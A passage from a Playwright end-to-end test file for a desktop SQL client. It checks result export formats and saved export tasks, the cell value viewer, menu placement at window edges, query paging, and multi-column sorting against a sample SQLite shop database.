  const openResultExport = () => panel.locator(".export-button").getByRole("button", { name: "Export…" }).click();
  // The dialog archetype (ADR-100): a header with the title and one sentence, the format as a
  // segmented control whose arrows move the choice, and a footer with Save as task… at the left
  // and Cancel then Export… at the right.
  {
    await openResultExport();
    const dialog = page.getByRole("dialog", { name: "Export result" });
    const footer = dialog.locator(".dialog-footer");
    await footer.waitFor();
    assert.equal(await dialog.locator(".dialog-header h2").innerText(), "Export result");
    assert.equal(await dialog.locator(".dialog-header .dialog-description").innerText(), "Write the rows of this result to a file.");
    assert.ok(await dialog.getByRole("button", { name: "Close dialog" }).isVisible());
    const segments = dialog.getByRole("radiogroup", { name: "Format" });
    assert.deepEqual(await segments.getByRole("radio").allInnerTexts(), ["CSV", "Excel", "JSON", "SQL", "Other"]);
    assert.equal(await exportFormat(dialog), "csv");
    await segments.getByRole("radio", { name: "CSV", exact: true }).focus();
    await page.keyboard.press("ArrowRight");
    assert.equal(await exportFormat(dialog), "xlsx");
    assert.equal(await segments.getByRole("radio", { name: "Excel", exact: true }).evaluate((radio) => radio === document.activeElement), true);
    await page.keyboard.press("ArrowLeft");
    assert.equal(await exportFormat(dialog), "csv");
    assert.deepEqual(await footer.locator(".dialog-footer-secondary button").allInnerTexts(), ["Save as task…"]);
    assert.deepEqual(await footer.locator(".modal-actions button").allInnerTexts(), ["Cancel", "Export…"]);
    const secondary = await footer.locator(".dialog-footer-secondary").boundingBox();
    const actions = await footer.locator(".modal-actions").boundingBox();
    const footerBox = await footer.boundingBox();
    assert.ok(secondary.x - footerBox.x < footerBox.width / 4, "Save as task… sits at the left");
    assert.ok(secondary.x + secondary.width < actions.x, "the actions sit right of it");
    assert.ok(footerBox.x + footerBox.width - (actions.x + actions.width) < footerBox.width / 8, "Cancel and Export… sit at the right");
    assert.ok((await dialog.boundingBox()).width <= 561, "a short form is 560px wide");
    await shot("sdb-583-export-dialog-light");
    await darkShot("sdb-583-export-dialog-dark");
    await footer.getByRole("button", { name: "Cancel", exact: true }).click();
    await dialog.waitFor({ state: "detached" });
  }
  assert.match(
    await exportWith(openResultExport, "Export result", "csv", exportPath("result.csv"), async (dialog) => {
      // A new user's defaults (SDB-66): a comma, UTF-8 with a BOM and formula escaping on.
      assert.equal(await dialog.getByRole("combobox", { name: /^Delimiter/ }).inputValue(), ",");
      assert.equal(await dialog.getByRole("combobox", { name: /^Encoding/ }).inputValue(), "utf8Bom");
      assert.ok(await dialog.getByRole("checkbox", { name: /^Escape formulas/ }).isChecked());
    }),
    /^Exported 6 rows to /,
  );
  const csv = readFileSync(exportPath("result.csv"), "utf8");
  assert.ok(csv.startsWith("\ufeffcountry,orders,total\r\n"), csv.slice(0, 40));
  assert.equal(csv.trimEnd().split("\r\n").length, 7);
  await exportWith(openResultExport, "Export result", "json", exportPath("result.json"));
  const exported = JSON.parse(readFileSync(exportPath("result.json"), "utf8"));
  assert.equal(exported.length, 6);
  assert.equal(typeof exported[0].total, "number");
  await exportWith(openResultExport, "Export result", "markdown", exportPath("result.md"));
  const md = readFileSync(exportPath("result.md"), "utf8").trimEnd().split("\n");
  assert.equal(md.length, 8);
  assert.equal(md[1], "| --- | ---: | ---: |");
  // Every row: the query runs again in a new session and streams to the file, with a
  // semicolon, plain UTF-8 and no header.
  const streamed = await exportWith(openResultExport, "Export result", "csv", exportPath("streamed.csv"), async (dialog) => {
    await dialog.getByRole("radio", { name: "Every row: run the query again" }).check();
    await dialog.getByText("It runs again in a new session").waitFor();
    await dialog.getByRole("combobox", { name: /^Delimiter/ }).selectOption(";");
    await dialog.getByRole("checkbox", { name: "Column names as the first row" }).uncheck();
    await dialog.getByRole("combobox", { name: /^Encoding/ }).selectOption("utf8");
  });
  assert.match(streamed, /^Exported 6 rows to /);
  const streamedLines = readFileSync(exportPath("streamed.csv"), "utf8").trimEnd().split("\r\n");
  assert.equal(streamedLines.length, 6);
  assert.deepEqual(streamedLines.map((line) => line.split(";").length), [3, 3, 3, 3, 3, 3]);
  assert.ok(!streamedLines[0].startsWith("\ufeff"));
  // A selection: its rows and its columns, from the grid's menu.
  {
    const grid = await panel.locator(".grid-scroller").boundingBox();
    await page.mouse.click(grid.x + 80, grid.y + 34 + 12);
    await page.keyboard.press("Shift+ArrowDown");
    await page.keyboard.press("Shift+ArrowRight");
    const openSelection = async () => {
      await page.mouse.click(grid.x + 80, grid.y + 34 + 12, { button: "right" });
      await panel.getByRole("menuitem", { name: "Export selection…" }).click();
    };
    const selected = await exportWith(openSelection, "Export selection", "tsv", exportPath("selection.tsv"), async (dialog) => {
      // The dialog opens with the last export's choices (SDB-66): no header, as above.
      const header = dialog.getByRole("checkbox", { name: "Column names as the first row" });
      assert.equal(await header.isChecked(), false);
      await header.check();
    });
    assert.match(selected, /^Exported 2 rows to /);
    const tsv = readFileSync(exportPath("selection.tsv"), "utf8").replace(/^\ufeff/, "").trimEnd().split("\n");
    assert.equal(tsv[0], "country\torders");
    assert.equal(tsv.length, 3);
  }

  // Needs (e2e/steps.mjs): exports the result the export step left.
  step("saved tasks: a streaming export saved as a task runs again from Tasks and from the command line, and its history shows both (SDB-33)", { needs: ["export: the loaded result, every row run again with CSV options, and a selection"] });
  {
    // A task's files go to a folder it names, a new file each run (ADR-089).
    const taskOut = join(userDir, "task-out");
    mkdirSync(taskOut, { recursive: true });
    await page.evaluate((target) => (window.__spelaionOpenFolder = target), taskOut);
    await openResultExport();
    const dialog = page.getByRole("dialog", { name: "Export result" });
    await dialog.waitFor();
    await chooseExportFormat(dialog, "csv");
    // Only an export that runs again can be saved: the loaded rows are this result only.
    await dialog.getByRole("radio", { name: /^The rows loaded/ }).check();
    assert.ok(await dialog.getByRole("button", { name: "Save as task…" }).isDisabled());
    await dialog.getByRole("radio", { name: "Every row: run the query again" }).check();
    await dialog.getByRole("button", { name: "Save as task…" }).click();
    const save = page.getByRole("dialog", { name: "Save as task" });
    await save.waitFor();
    await save.getByRole("textbox", { name: "Name" }).fill("Smoke orders");
    await save.getByRole("textbox", { name: "Folder" }).fill("Smoke");
    await save.getByRole("button", { name: "Choose…" }).click();
    assert.equal(await save.getByRole("textbox", { name: "Save files to" }).inputValue(), taskOut);
    await save.getByRole("button", { name: "Save task" }).click();
    await save.getByText("Saved as task “Smoke orders”.").waitFor();
    await shot("03d-task-saved");
    await save.getByRole("button", { name: "Done" }).click();
    await save.waitFor({ state: "detached" });
    await dialog.getByRole("button", { name: "Cancel", exact: true }).click();
    await dialog.waitFor({ state: "detached" });
    await page.evaluate(() => delete window.__spelaionOpenFolder);

    // Run from the Tasks view: nothing asks on a SQLite connection without a type.
    const tasksButton = page.locator('.activity-bar [data-command="view.tasks"]');
    await tasksButton.click();
    const tasksPage = page.locator(".tasks-page");
    await tasksPage.locator(".tasks-folder-name", { hasText: "Smoke" }).waitFor();
    await tasksPage.locator('[data-task="Smoke orders"]').click();
    await tasksPage.getByRole("button", { name: "Run", exact: true }).click();
    await tasksPage.locator(".tasks-result", { hasText: /^Done: 6 rows/ }).waitFor();
    await tasksPage.locator('.tasks-run[data-origin="app"][data-state="succeeded"]').waitFor();
    await shot("03d-task-run");
    const firstFiles = readdirSync(taskOut).filter((f) => f.endsWith(".csv"));
    assert.equal(firstFiles.length, 1);
    const firstFile = readFileSync(join(taskOut, firstFiles[0]), "utf8");
    assert.equal(firstFile.replace(/^\ufeff/, "").trimEnd().split(/\r?\n/).length, 7);

    // The same task from the command line, as a scheduler would run it: a second file, never
    // over the first, with the same rows.
    const printed = execFileSync(cli, ["task", "run", "smoke ORDERS"], { env: { ...process.env, SPELAION_USER_DIR: userDir }, encoding: "utf8" });
    assert.match(printed, /^6 rows/);
    const files = readdirSync(taskOut).filter((f) => f.endsWith(".csv"));
    assert.equal(files.length, 2);
    for (const file of files) assert.equal(readFileSync(join(taskOut, file), "utf8"), firstFile);

    // Its history shows both runs, the newest first: reopening the view reads them again.
    await tasksButton.click();
    await tasksPage.waitFor({ state: "detached" });
    await tasksButton.click();
    await tasksPage.locator('[data-task="Smoke orders"]').click();
    const runs = tasksPage.locator(".tasks-run");
    await runs.nth(1).waitFor();
    assert.equal(await runs.count(), 2);
    assert.equal(await runs.nth(0).getAttribute("data-origin"), "cli");
    assert.equal(await runs.nth(1).getAttribute("data-origin"), "app");
    await runs.nth(0).getByText("From the command line").waitFor();
    await runs.nth(0).getByRole("button", { name: "Show log" }).click();
    await runs.nth(0).locator(".tasks-log", { hasText: "started from the command line" }).waitFor();
    await shot("03d-task-history");
    await tasksButton.click();
    await tasksPage.waitFor({ state: "detached" });
  }

  step("cell viewer: pretty JSON, hex dump of bytes, full text");
  panel = await newQuery(
    "Shop (SQLite)",
    "select json_object('a', json_array(1, 2)) as doc, x'48656c6c6f00ff' as raw, 'line 1' || char(10) || 'line 2' as txt;",
  );
  await run(panel);
  await panel.locator(ROWS, { hasText: "1 row" }).waitFor();
  const viewerToggle = panel.getByRole("button", { name: "Cell value panel" });
  const closedToggleBox = await viewerToggle.boundingBox();
  const closedGridBox = await panel.locator(".grid-scroller").boundingBox();
  assert.ok(closedToggleBox.x >= closedGridBox.x + closedGridBox.width, "the viewer control is to the right of the grid");
  await viewerToggle.click();
  const viewer = panel.getByRole("complementary", { name: "Cell value" });
  await viewer.getByText("Select a cell to see its value.").waitFor();
  assert.ok((await viewerToggle.boundingBox()).x >= (await viewer.boundingBox()).x + (await viewer.boundingBox()).width, "the viewer control stays to the right of the open panel");
  assert.equal(await viewerToggle.getAttribute("aria-pressed"), "true");
  const viewerResize = panel.getByRole("separator", { name: "Resize cell value panel" });
  // The panel's width as the separator reports it, once the page shows that width.
  const viewerWidthNow = async () => {
    const handle = await page.waitForFunction(() => {
      const separator = document.querySelector('.tab-panel:not([hidden]) [role="separator"][aria-label="Resize cell value panel"]');
      const shown = separator && document.getElementById(separator.getAttribute("aria-controls"));
      const width = Number(separator?.getAttribute("aria-valuenow"));
      return shown && Math.abs(shown.getBoundingClientRect().width - width) < 1 ? width : false;
    });
    return handle.jsonValue();
  };
  // Waits for the panel's width to pass a check, and returns it (or the last one, to report it).
  const viewerWidthWhen = async (check) => {
    const deadline = Date.now() + 10_000;
    for (;;) {
      const width = await viewerWidthNow();
      if (check(width) || Date.now() > deadline) return width;
      await page.waitForTimeout(50);
    }
  };
  // Press on the separator only once the panel has opened and stopped moving.
  const beforeWidth = await viewerWidthNow();
  const resizeBox = await settledBox(viewerResize);
  await page.mouse.move(resizeBox.x + resizeBox.width / 2, resizeBox.y + resizeBox.height / 2);
  await page.mouse.down();
  await page.mouse.move(resizeBox.x - 80, resizeBox.y + resizeBox.height / 2, { steps: 5 });
  await page.mouse.up();
  const wider = await viewerWidthWhen((width) => width > beforeWidth + 50);
  if (!(wider > beforeWidth + 50)) {
    // Its maximum follows the window: a screen smaller than the window's 1400×900 shrinks the
    // window, and with it the room to widen (CI gives its runner a larger screen, SDB-155).
    const room = await page.evaluate(() => {
      const separator = document.querySelector('.tab-panel:not([hidden]) [role="separator"][aria-label="Resize cell value panel"]');
      return `its maximum is ${separator?.getAttribute("aria-valuemax")}, in a window of ${innerWidth}×${innerHeight}`;
    });
    assert.fail(`drag should widen the viewer: ${beforeWidth} → ${wider} (${room})`);
  }
  await viewerResize.focus();
  await page.keyboard.press("ArrowRight");
  const narrower = await viewerWidthWhen((width) => width < wider);
  assert.ok(narrower < wider, `keyboard should resize the viewer: ${wider} → ${narrower}`);
  await viewerToggle.click();
  await viewer.waitFor({ state: "detached" });
  assert.equal(await viewerToggle.getAttribute("aria-pressed"), "false");
  await viewerToggle.click();
  await viewer.getByText("Select a cell to see its value.").waitFor();
  const reopenedWidth = await viewerWidthWhen((width) => Math.abs(width - narrower) < 2);
  assert.ok(Math.abs(reopenedWidth - narrower) < 2, `the viewer keeps its width after toggling: ${narrower} → ${reopenedWidth}`);
  const viewerGrid = await panel.locator(".grid-scroller").boundingBox();
  await page.mouse.click(viewerGrid.x + 80, viewerGrid.y + 34 + 12);
  await viewer.locator(".cell-viewer-json").waitFor();
  assert.equal(await viewer.locator(".cell-viewer-value").innerText(), '{\n  "a": [\n    1,\n    2\n  ]\n}');
  await page.keyboard.press("ArrowRight");
  await viewer.locator(".cell-viewer-hex", { hasText: "48 65 6c 6c 6f 00 ff" }).waitFor();
  assert.match(await viewer.locator(".cell-viewer-value").innerText(), /^00000000 {2}48 65 6c 6c 6f 00 ff .* {2}Hello\.\.$/);
  await viewer.getByText("7 bytes").waitFor();
  await shot("03d-cell-viewer");
  await page.keyboard.press("ArrowRight");
  await viewer.locator(".cell-viewer-text").waitFor();
  assert.equal(await viewer.locator(".cell-viewer-value").innerText(), "line 1\nline 2");
  // The row view lists every column; picking one goes back to that cell.
  await viewer.getByRole("button", { name: "Row", exact: true }).click();
  await viewer.locator(".row-field").nth(2).waitFor();
  assert.deepEqual(await viewer.locator(".row-field dt").allInnerTexts(), ["doc TEXT", "raw BLOB", "txt TEXT"]);
  assert.equal(await viewer.locator(".row-field dd").nth(1).innerText(), "\\x48656c6c6f00ff");
  await shot("03e-row-view");
  await viewer.getByRole("button", { name: "Show the value of doc" }).focus();
  await page.keyboard.press("Enter");
  await viewer.locator(".cell-viewer-json").waitFor();
  // The panel's tabs are its only views, in the same order in each; the strip has one button,
  // which opens the panel on Cell whichever tab was used last.
  const viewTabs = viewer.getByRole("group", { name: "View", exact: true });
  assert.deepEqual(await viewTabs.getByRole("button").allInnerTexts(), ["Cell", "Row", "Numbers", "Groups"]);
  assert.equal(await panel.locator(".result-side-actions button").count(), 1, "the strip has one button");
  await viewTabs.getByRole("button", { name: "Row", exact: true }).click();
  await viewer.locator(".row-field").first().waitFor();
  assert.deepEqual(await viewTabs.getByRole("button").allInnerTexts(), ["Cell", "Row", "Numbers", "Groups"]);
  await viewerToggle.click();
  await viewer.waitFor({ state: "detached" });
  await viewerToggle.click();
  await viewer.locator(".cell-viewer-json").waitFor();
  assert.equal(await viewTabs.getByRole("button", { name: "Cell", exact: true }).getAttribute("aria-pressed"), "true", "the panel opens on Cell");
  // The value toolbar's icon buttons keep their names; Wrap text says whether it is on.
  const wrapToggle = viewer.getByRole("button", { name: "Wrap text", exact: true });
  const wrapWas = await wrapToggle.getAttribute("aria-pressed");
  await wrapToggle.click();
  assert.notEqual(await wrapToggle.getAttribute("aria-pressed"), wrapWas);
  await wrapToggle.click();
  assert.equal(await wrapToggle.getAttribute("aria-pressed"), wrapWas);
  await viewer.getByRole("button", { name: "Copy value", exact: true }).click();
  await viewer.getByRole("status").filter({ hasText: /^Copied$/ }).waitFor();
  await viewer.getByRole("button", { name: "Save to file…", exact: true }).waitFor();
  // At the panel's narrowest, the tabs and the icons neither overlap nor get cut.
  const roomyWidth = await viewerWidthNow();
  await viewerResize.focus();
  await page.keyboard.press("Home");
  await viewerWidthWhen((width) => width <= 200);
  const crowded = await viewer.evaluate((aside) => {
    const panelBox = aside.getBoundingClientRect();
    const items = [...aside.querySelectorAll(".viewer-tabs button, .cell-viewer-toolbar button, .cell-viewer-close")];
    const name = (el) => el.getAttribute("aria-label") ?? el.textContent;
    const boxes = items.map((el) => [el, el.getBoundingClientRect()]);
    const problems = [];
    for (const [el, box] of boxes) {
      if (el.scrollWidth > el.clientWidth + 1) problems.push(`${name(el)} is cut`);
      if (box.left < panelBox.left - 0.5 || box.right > panelBox.right + 0.5) problems.push(`${name(el)} is outside the panel`);
    }
    for (let i = 0; i < boxes.length; i++) {
      for (let j = i + 1; j < boxes.length; j++) {
        const [a, ab] = boxes[i];
        const [b, bb] = boxes[j];
        if (ab.left < bb.right - 0.5 && bb.left < ab.right - 0.5 && ab.top < bb.bottom - 0.5 && bb.top < ab.bottom - 0.5) problems.push(`${name(a)} overlaps ${name(b)}`);
      }
    }
    return problems;
  });
  assert.deepEqual(crowded, [], "the panel's header at its narrowest");
  await shot("03f-cell-viewer-narrow");
  while ((await viewerWidthNow()) < roomyWidth - 8) await page.keyboard.press("ArrowLeft");
  await panel.locator(".grid-scroller").focus();
  await page.keyboard.press("Escape");
  await viewer.waitFor({ state: "detached" });

  step("grid menu and filter submenu stay visible near the window edges");
  await setHistorySaving("Shop (SQLite)", false);
  panel = await newQuery("Shop (SQLite)", "select id as a, id as b, id as c, id as d, id as e, id as f, id as g, id as h, id as i, id as j, id as k, id as l from orders limit 100;");
  await run(panel);
  await panel.locator(ROWS, { hasText: "100 rows" }).waitFor();
  const edgeGrid = panel.locator(".grid-scroller");
  // The grid's box once rows stop arriving and the layout has stopped moving (SDB-624).
  const edgeBox = await settledBox(edgeGrid);
  await page.mouse.click(edgeBox.x + edgeBox.width - 30, edgeBox.y + edgeBox.height - 30, { button: "right" });
  const edgeMenu = panel.locator(".result-grid-menu");
  await edgeMenu.waitFor();
  // "100 rows" shows before the statement has finished; "Export selection…" appears in the
  // menu once the result is complete. Every item is there before the menu is measured.
  await edgeMenu.getByRole("menuitem", { name: "Export selection…" }).waitFor();
  await settledBox(edgeMenu);
  const withinWindow = async (locator) => {
    const box = await locator.boundingBox();
    const viewport = await page.evaluate(() => ({ width: window.innerWidth, height: window.innerHeight }));
    assert.ok(box.x >= 0 && box.y >= 0 && box.x + box.width <= viewport.width && box.y + box.height <= viewport.height, JSON.stringify({ box, viewport }));
  };
  const hitTarget = async (locator) => locator.evaluate((element) => {
    const box = element.getBoundingClientRect();
    const hit = document.elementFromPoint(box.left + box.width / 2, box.top + box.height / 2);
    return hit !== null && element.contains(hit);
  });
  await withinWindow(edgeMenu);
  await edgeMenu.getByRole("menuitem", { name: "Copy ▸" }).hover();
  const edgeCopy = panel.getByRole("menu", { name: "Copy", exact: true });
  await edgeCopy.waitFor();
  await withinWindow(edgeCopy);
  assert.ok(await hitTarget(edgeCopy.getByRole("menuitem", { name: "Copy as SQL INSERT" })));
  const filterItem = edgeMenu.getByRole("menuitem", { name: "Filter ▸" });
  await filterItem.hover();
  const edgeSubmenu = panel.getByRole("menu", { name: "Filter", exact: true });
  await edgeSubmenu.waitFor();
  await withinWindow(edgeSubmenu);
  const customFilter = edgeSubmenu.getByRole("menuitem", { name: "Custom filter…" });
  assert.ok(await hitTarget(customFilter));
  // Into the submenu the way a person goes: sideways from "Filter ▸" into the submenu, which
  // sits beside it, then along the submenu to the item, never over the menu's other items.
  {
    const from = await filterItem.boundingBox();
    const sub = await settledBox(edgeSubmenu);
    const target = await settledBox(customFilter);
    const rowY = Math.min(Math.max(from.y + from.height / 2, sub.y + 4), sub.y + sub.height - 4);
    await page.mouse.move(target.x + target.width / 2, rowY, { steps: 8 });
    await page.mouse.move(target.x + target.width / 2, target.y + target.height / 2, { steps: 8 });
  }
  await customFilter.click();
  await page.getByRole("dialog", { name: "Custom filter" }).getByRole("button", { name: "Cancel" }).click();
  await page.keyboard.press("Control+w");
  await setHistorySaving("Shop (SQLite)", true);

  step("query pages: limit, count, scroll to fetch more, and navigate");
  await setHistorySaving("Shop (SQLite)", false);
  panel = await newQuery("Shop (SQLite)", "select * from orders order by id;");
  await run(panel);
  await panel.locator(ROWS, { hasText: "500 rows" }).waitFor();
  const queryPages = panel.getByRole("group", { name: "Query result pages" });
  await queryPages.getByText("rows 1–500").waitFor();
  await panel.getByRole("button", { name: "Select all cells", exact: true }).click();
  await panel.locator(".grid-selection").getByText("All 500 rows selected", { exact: true }).waitFor();
  await page.keyboard.press("Control+Home");
  const accessibleGrid = panel.getByRole("grid");
  await accessibleGrid.focus();
  await accessibleGrid.getByRole("gridcell", { name: /Row 1, id \(INTEGER\): 1/ }).waitFor();
  await page.keyboard.press("ArrowRight");
  await accessibleGrid.getByRole("gridcell", { name: /Row 1, customer_id/ }).waitFor();
  await panel.getByText("Loaded rows only", { exact: true }).waitFor();
  assert.match(await panel.getByRole("searchbox", { name: "Filter rows" }).getAttribute("aria-describedby"), /.+/);
  const countButton = queryPages.getByRole("button", { name: "Count", exact: true });
  const nextButton = queryPages.getByRole("button", { name: "Next page" });
  const countBefore = await countButton.boundingBox();
  const nextBefore = await nextButton.boundingBox();
  // Reproduce the loading styles separately: the local count can finish before
  // Playwright can observe it, but its controls must occupy the same space.
  await countButton.evaluate((button) => {
    button.querySelector(".query-count-label").classList.add("busy");
    const spinner = document.createElement("span");
    spinner.className = "query-count-spinner";
    button.append(spinner);
  });
  const countDuring = await countButton.boundingBox();
  const nextDuring = await nextButton.boundingBox();
  assert.ok(Math.abs(countDuring.width - countBefore.width) < 1, "count button keeps its width while loading");
  assert.ok(Math.abs(nextDuring.x - nextBefore.x) < 1, "count loading does not move adjacent controls");
  await countButton.evaluate((button) => {
    button.querySelector(".query-count-label").classList.remove("busy");
    button.querySelector(".query-count-spinner").remove();
  });
  await countButton.click();
  await queryPages.getByText("rows 1–500 of 50,000").waitFor();
  await shot("04a-query-pages");
  const previousPageResult = await panel.getByRole("button", { name: /^Result 1(?!\d)/ }).elementHandle();
  await queryPages.getByLabel("Rows per page").selectOption("100");
  await page.waitForFunction((el) => !el.isConnected, previousPageResult);
  await panel.locator(ROWS, { hasText: "100 rows" }).waitFor();
  await panel.locator(".grid-scroller").evaluate((el) => { el.scrollTop = el.scrollHeight; });
  await panel.locator(ROWS, { hasText: "200 rows" }).waitFor();
  await queryPages.getByRole("button", { name: "Next page" }).click();
  await queryPages.getByText("rows 101–200").waitFor();
  await page.waitForFunction((el) => !el.disabled, await queryPages.getByRole("button", { name: "Previous page" }).elementHandle());
  await queryPages.getByRole("button", { name: "Previous page" }).click();
  await queryPages.getByText("rows 1–100").waitFor();

  // Needs (e2e/steps.mjs): on the paged orders query the step before opened.
  step("query pages: a page and a row past the ones loaded are read by keyset pages (SDB-386)", { needs: ["query pages: limit, count, scroll to fetch more, and navigate"] });
  {
    // Page 9 holds rows 801–900: the pages before it are loaded first, in order.
    const queryPageNumber = queryPages.getByRole("textbox", { name: "Page number" });
    await queryPageNumber.fill("9");
    await queryPageNumber.press("Enter");
    await panel.locator(ROWS, { hasText: "900 rows" }).waitFor();
    await queryPages.getByText("rows 801–900").waitFor();
    // Row 1,050 (Ctrl+G): loaded up to it, then selected. What go to row guarantees is that row
    // loaded and selected: shown at the grid's end, it can make the grid fetch its next page as
    // scrolling to the end always does (SDB-421), so the count is 1,050 or one page more.
    await panel.locator(".grid-scroller").focus();
    await page.keyboard.press("Control+g");
    await panel.getByRole("dialog", { name: "Go to row" }).getByRole("textbox", { name: "Go to row" }).fill("1050");
    await page.keyboard.press("Enter");
    await panel.getByRole("grid").getByRole("gridcell", { name: /^Row 1,050, id \(INTEGER\): 1050$/ }).waitFor();
    await panel.locator(ROWS, { hasText: /^(1,050|1,150) rows/ }).waitFor();
    await queryPages.getByRole("button", { name: "First page" }).click();
    await queryPages.getByText("rows 1–100").waitFor();
  }

  // Needs (e2e/steps.mjs): on the paged orders query, at the page the step before left.
  step("query pages: a header sort reads the query again in that order, by two columns", { needs: ["query pages: a page and a row past the ones loaded are read by keyset pages (SDB-386)"] });
  {
    const pagedGrid = () => panel.locator(".grid-scroller");
    // A sort read from the server mounts a new grid: wait until it is laid out.
    const pagedBox = () => settledBox(pagedGrid());
    const pagedWidths = async () => (await pagedGrid().getAttribute("data-column-widths")).split(",").map(Number);
    // Row numbers take 52 px while the result has under 10,000 rows.
    const headerX = async (column) => 52 + (await pagedWidths()).slice(0, column).reduce((sum, width) => sum + width, 0) + 20;
    const clickPaged = async (column, shift) => {
      const box = await pagedBox();
      const x = await headerX(column);
      if (shift) await page.keyboard.down("Shift");
      await page.mouse.click(box.x + x, box.y + 18);
      if (shift) await page.keyboard.up("Shift");
    };
    const firstRows = async (rows) => {
      const box = await pagedBox();
      const before = await page.evaluate(() => window.__copied.length);
      await pagedGrid().evaluate((el) => {
        el.scrollTop = 0;
        el.scrollLeft = 0;
      });
      await page.mouse.click(box.x + 52 + 20, box.y + 34 + 12);
      await page.keyboard.press("Shift+ArrowRight");
      for (let i = 1; i < rows; i++) await page.keyboard.press("Shift+ArrowDown");
      await page.keyboard.press("Control+c");
      return (await copied(before + 1)).trimEnd().split("\n").map((line) => line.split("\t").map(Number));
    };
    const inOrder = (rows) => {
      for (let i = 1; i < rows.length; i++) {
        const [[idA, customerA], [idB, customerB]] = [rows[i - 1], rows[i]];
        assert.ok(customerA < customerB || (customerA === customerB && idA > idB), `${customerA}/${idA} then ${customerB}/${idB}`);
      }
    };
    // customer_id repeats: the server orders every row by it, then by the key.
    await clickPaged(1, false);
    await panel.locator('.grid-scroller[aria-label$="sorted by customer_id, ascending"]').waitFor();
    await panel.locator(ROWS, { hasText: "100 rows" }).waitFor();
    // Shift+click id twice: the second key, descending.
    await clickPaged(0, true);
    await panel.locator('.grid-scroller[aria-label$="sorted by customer_id, ascending, then by id, ascending"]').waitFor();
    await panel.locator(ROWS, { hasText: "100 rows" }).waitFor();
    await clickPaged(0, true);
    await panel.locator('.grid-scroller[aria-label$="sorted by customer_id, ascending, then by id, descending"]').waitFor();
    await panel.locator(ROWS, { hasText: "100 rows" }).waitFor();
    assert.equal(await pagedGrid().getAttribute("data-sort"), "1:asc,0:desc");
    const firstPage = await firstRows(100);
    assert.equal(firstPage.length, 100);
    inOrder(firstPage);
    // The sort ran on the server, over all 50,000 rows: the first customer's newest order is
    // first, which was not among the 200 rows (ids 1 to 200) loaded before.
    assert.ok(firstPage[0][0] > 200, `the first row is order ${firstPage[0][0]}`);
    // The sort is the pages' own order: scrolling still fetches the next page, in order.
    await pagedGrid().evaluate((el) => { el.scrollTop = el.scrollHeight; });
    await panel.locator(ROWS, { hasText: "200 rows" }).waitFor();
    const twoPages = await firstRows(200);
    assert.equal(twoPages.length, 200);
    inOrder(twoPages);
    assert.deepEqual(twoPages.slice(0, 100), firstPage);
    await shot("04a1-query-pages-sorted");
    // total is a REAL: its values do not round-trip as literals, so the query cannot be read
    // again in that order. The loaded rows are sorted, and the grid says so.
    await clickPaged(3, false);
    await panel.locator('.grid-scroller[aria-label$="sorted by total, ascending"]').waitFor();
    // Selecting down to row 200 fetched one more page: the note counts the rows loaded.
    await panel.getByText(/^Sorted the \d+ rows loaded only: this query cannot be read again in that order\.$/).waitFor();
    // Back to the query's own order: read again from the server, its first page.
    await clickPaged(3, false);
    await clickPaged(3, false);
    await panel.locator('.grid-scroller[data-sort=""]').waitFor();
    await panel.locator(ROWS, { hasText: "100 rows" }).waitFor();
    assert.deepEqual((await firstRows(2)).map((row) => row[0]), [1, 2]);
  }
  await page.keyboard.press("Control+w");
  await setHistorySaving("Shop (SQLite)", true);

  step("SQLite: an explicit LIMIT keeps the original 50,000-row result");
  panel = await newQuery("Shop (SQLite)", "select * from orders limit 50000;");
  await run(panel);
  await panel.locator(ROWS, { hasText: "50,000 rows" }).waitFor();
  assert.equal(await panel.getByText("Loaded rows only", { exact: true }).count(), 0);
  await panel.locator(".grid-scroller").evaluate((el) => (el.scrollTop = 24 * 25_000));
  await page.waitForTimeout(500);
  await shot("04-grid-scroll");

  // Needs (e2e/steps.mjs): on the 50,000-row tab the step before opened.
  step("sort: header clicks sort the 50,000 rows in the core and undo it", { needs: ["SQLite: an explicit LIMIT"] });
  const sortGrid = panel.locator(".grid-scroller");
  await sortGrid.evaluate((el) => {
    el.scrollTop = 0;
    el.scrollLeft = 0;
  });
  // A point of the grid, measured where the grid is when it is used: a step in between (the
  // interface size, a panel opened over the results) can move it.
  const sortAt = async (x, y) => {
    const box = await settledBox(sortGrid);
    return [box.x + x, box.y + y];
  };
  // Row numbers take 60 px with 50,000 rows; read automatic widths from the real grid.
  const ROW_GUTTER_50K = 60;
  const ID_X = ROW_GUTTER_50K + 20;
  const initialWidths = (await sortGrid.getAttribute("data-column-widths")).split(",").map(Number);
  const TOTAL_X = ROW_GUTTER_50K + initialWidths.slice(0, 3).reduce((sum, width) => sum + width, 0) + 20;
  const sortedAs = (label) => panel.locator(`.grid-scroller[aria-label="Result with 50,000 rows${label}"]`).waitFor();
  const clickHeader = async (x) => page.mouse.click(...(await sortAt(x, 18)));
  const copyFirstRows = async (column, rows) => {
    const before = await page.evaluate(() => window.__copied.length);
    await sortGrid.evaluate((el) => {
      el.scrollTop = 0;
      el.scrollLeft = 0;
    });
    await page.mouse.click(...(await sortAt(ID_X, 34 + 12)));
    for (let i = 0; i < column; i++) await page.keyboard.press("ArrowRight");
    for (let i = 1; i < rows; i++) await page.keyboard.press("Shift+ArrowDown");
    await page.keyboard.press("Control+c");
    return (await copied(before + 1)).trimEnd().split("\n");
  };
  await clickHeader(ID_X);
  await sortedAs(", sorted by id, ascending");
  await clickHeader(ID_X);
  await sortedAs(", sorted by id, descending");
  assert.deepEqual(await copyFirstRows(0, 2), ["50000", "49999"]);
  await clickHeader(TOTAL_X);
  await sortedAs(", sorted by total, ascending");
  await clickHeader(TOTAL_X);
  await sortedAs(", sorted by total, descending");
  const totals = (await copyFirstRows(3, 20)).map(Number);
  assert.equal(totals.length, 20);
  for (let i = 1; i < totals.length; i++) assert.ok(totals[i - 1] >= totals[i], `${totals[i - 1]} >= ${totals[i]}`);
  await shot("04b-grid-sorted");
  await clickHeader(TOTAL_X);
  await sortedAs("");
  assert.deepEqual(await copyFirstRows(0, 2), ["1", "2"]);

  // Needs (e2e/steps.mjs): on the 50,000-row grid, with the positions the sort step measured.
  step("sort: Shift+click adds a second column to the sort, a plain click starts over", { needs: ["sort: header clicks sort the 50,000 rows"] });
  {
    const customerX = ROW_GUTTER_50K + initialWidths[0] + 20;
    const shiftClickHeader = async (x) => {
      await page.keyboard.down("Shift");
      await clickHeader(x);
      await page.keyboard.up("Shift");
    };
    await clickHeader(customerX);
    await sortedAs(", sorted by customer_id, ascending");
    await shiftClickHeader(TOTAL_X);
    await sortedAs(", sorted by customer_id, ascending, then by total, ascending");
    await shiftClickHeader(TOTAL_X);
